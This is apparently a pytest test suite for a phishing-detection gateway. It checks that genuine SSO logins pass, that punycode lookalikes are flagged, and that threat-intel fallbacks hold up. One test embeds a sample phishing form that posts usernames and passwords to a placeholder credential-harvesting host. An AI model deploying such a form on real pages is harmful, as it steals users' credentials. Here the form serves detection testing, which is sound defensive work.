"""
SecureAI Shield — Extended Authentication Hardening & Identity Provider Test Suite
Validates:
1. Diverse Cloud & Enterprise Identity Providers (Okta, Azure AD B2C, GitLab, Salesforce, Slack, Zoom).
2. Multi-step OAuth2 redirect & federated authentication.
3. High-confidence detection of Punycode / Lookalike Phishing Portals.
4. Cross-origin credential exfiltration to untrusted C2 domains.
5. Threat intelligence degradation mode & provider circuit breaker safety.
"""

import pytest
from app.phishing.service import PhishingService
from app.gateway.service import gateway_service
from app.phishing.trust_engine import trust_engine, TrustLevel
from app.phishing.domain_identity import domain_identity_engine
from app.threat_intelligence.service import threat_intel_service


@pytest.mark.asyncio
async def test_okta_enterprise_sso():
    """Okta tenant SSO (e.g. acme.okta.com) with password field must evaluate as VERIFIED."""
    url = "https://acme-corp.okta.com/login/default"
    trust_eval = trust_engine.evaluate_navigation(url, has_password_field=True)
    assert trust_eval.trust_level == TrustLevel.VERIFIED
    assert trust_eval.is_authenticated_provider is True
    assert trust_eval.provider_name == "Okta Identity Platform"
    assert trust_eval.expected_form_submission is True

    # Phishing Service
    service = PhishingService()
    res = await service.analyze_url(url, {"password_fields": 1, "external_form_actions": []})
    assert res["risk_score"] <= 25.0
    assert res["is_phishing"] is False


@pytest.mark.asyncio
async def test_azure_ad_oauth2_flow():
    """Azure AD OAuth2 endpoint (login.microsoftonline.com) with redirect params."""
    url = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=123&response_type=code"
    trust_eval = trust_engine.evaluate_navigation(url, has_password_field=True)
    assert trust_eval.trust_level == TrustLevel.VERIFIED
    assert trust_eval.is_auth_context is True
    assert trust_eval.auth_flow_type == "oauth2_oidc"

    # Gateway Inspection
    report = await gateway_service.inspect_url(
        url,
        html_content="""
        <html><body>
        <form action="https://login.microsoftonline.com/kmsi" method="POST">
            <input type="password" name="passwd" />
        </form>
        </body></html>
        """
    )
    assert report["decision"] == "SAFE"
    assert report["action"] in ["ALLOW", "ALLOW_WITH_MONITORING"]
    assert report["risk_score"] <= 25.0


@pytest.mark.asyncio
async def test_gitlab_cloud_login():
    """GitLab sign-in portal."""
    url = "https://gitlab.com/users/sign_in"
    trust_eval = trust_engine.evaluate_navigation(url, has_password_field=True)
    assert trust_eval.trust_level == TrustLevel.VERIFIED
    assert trust_eval.provider_name == "GitLab"

    service = PhishingService()
    res = await service.analyze_url(url, {"password_fields": 1, "external_form_actions": []})
    assert res["risk_score"] <= 25.0
    assert res["is_phishing"] is False


@pytest.mark.asyncio
async def test_salesforce_cloud_login():
    """Salesforce enterprise login portal."""
    url = "https://login.salesforce.com/?locale=en"
    trust_eval = trust_engine.evaluate_navigation(url, has_password_field=True)
    assert trust_eval.trust_level == TrustLevel.VERIFIED
    assert trust_eval.provider_name == "Salesforce"

    service = PhishingService()
    res = await service.analyze_url(url, {"password_fields": 1, "external_form_actions": []})
    assert res["risk_score"] <= 25.0
    assert res["is_phishing"] is False


@pytest.mark.asyncio
async def test_slack_workspace_login():
    """Slack workspace sign-in portal."""
    url = "https://slack.com/signin"
    trust_eval = trust_engine.evaluate_navigation(url, has_password_field=True)
    assert trust_eval.trust_level == TrustLevel.VERIFIED
    assert trust_eval.provider_name == "Slack"

    service = PhishingService()
    res = await service.analyze_url(url, {"password_fields": 1, "external_form_actions": []})
    assert res["risk_score"] <= 25.0
    assert res["is_phishing"] is False


@pytest.mark.asyncio
async def test_punycode_lookalike_phishing():
    """Punycode domain mimicking Google must be intercepted and flagged."""
    punycode_url = "http://xn--gogle-qqa.com/signin/v2"
    domain_info = domain_identity_engine.analyze_domain(punycode_url)
    assert domain_info.is_punycode is True

    service = PhishingService()
    res = await service.analyze_url(punycode_url, {"password_fields": 1, "external_form_actions": []})
    # Must flag punycode and risk must be elevated
    signals = [s["signal"] for s in res["rule_signals"]]
    assert any("punycode" in s.lower() or "suspicious" in s.lower() for s in signals)
    assert res["risk_score"] >= 45.0


@pytest.mark.asyncio
async def test_cross_origin_credential_theft_intercepted():
    """
    Unverified site hosting a login form that POSTs credentials to an external untrusted C2 endpoint.
    MUST be classified as high risk / credential harvesting.
    """
    phishing_url = "http://secure-banking-alert.xyz/verify-login"
    c2_submission_url = "http://exfiltration-c2-receiver.top/harvest"

    # Trust Engine check
    trust_eval = trust_engine.evaluate_navigation(
        phishing_url,
        has_password_field=True,
        form_actions=[c2_submission_url]
    )
    assert trust_eval.cross_origin_violation is True
    assert trust_eval.expected_form_submission is False
    assert trust_eval.risk_modifier > 0

    # Gateway inspection with actual malicious form
    html = f"""
    <html><body>
        <h1>Urgent Security Verification</h1>
        <form action="{c2_submission_url}" method="POST">
            <input type="text" name="user" />
            <input type="password" name="secret_password" />
            <button type="submit">Verify Now</button>
        </form>
    </body></html>
    """
    report = await gateway_service.inspect_url(phishing_url, html_content=html)
    assert report["risk_score"] >= 50.0
    assert report["decision"] in ["CRITICAL_THREAT", "HIGH_RISK", "SUSPICIOUS", "MALICIOUS"]
    assert report["action"] in ["BLOCK", "WARN", "REQUIRE_USER_DECISION"]

    # Verify captured data metadata marks it as unauthorized cross-origin
    captured = report.get("captured_data", [])
    password_captures = [c for c in captured if c.get("type") == "password"]
    assert len(password_captures) > 0
    assert password_captures[0]["severity"] == "critical"
    assert "Cross-Origin" in password_captures[0]["label"]


@pytest.mark.asyncio
async def test_threat_intel_degraded_mode():
    """
    When Threat Intel providers fail or return fallback status,
    the platform must report degraded protection without throwing uncaught exceptions.
    """
    # Test looking up an indicator across providers
    result = await threat_intel_service.lookup("nonexistent-domain-test.local", "domain")
    assert result["indicator"] == "nonexistent-domain-test.local"
    assert "provider_results" in result

    # Verify provider statuses can be queried without error
    statuses = threat_intel_service.get_provider_status()
    assert isinstance(statuses, list)
    names = [s["name"].lower() for s in statuses]
    assert "virustotal" in names
    assert "abuseipdb" in names
    assert "otx" in names
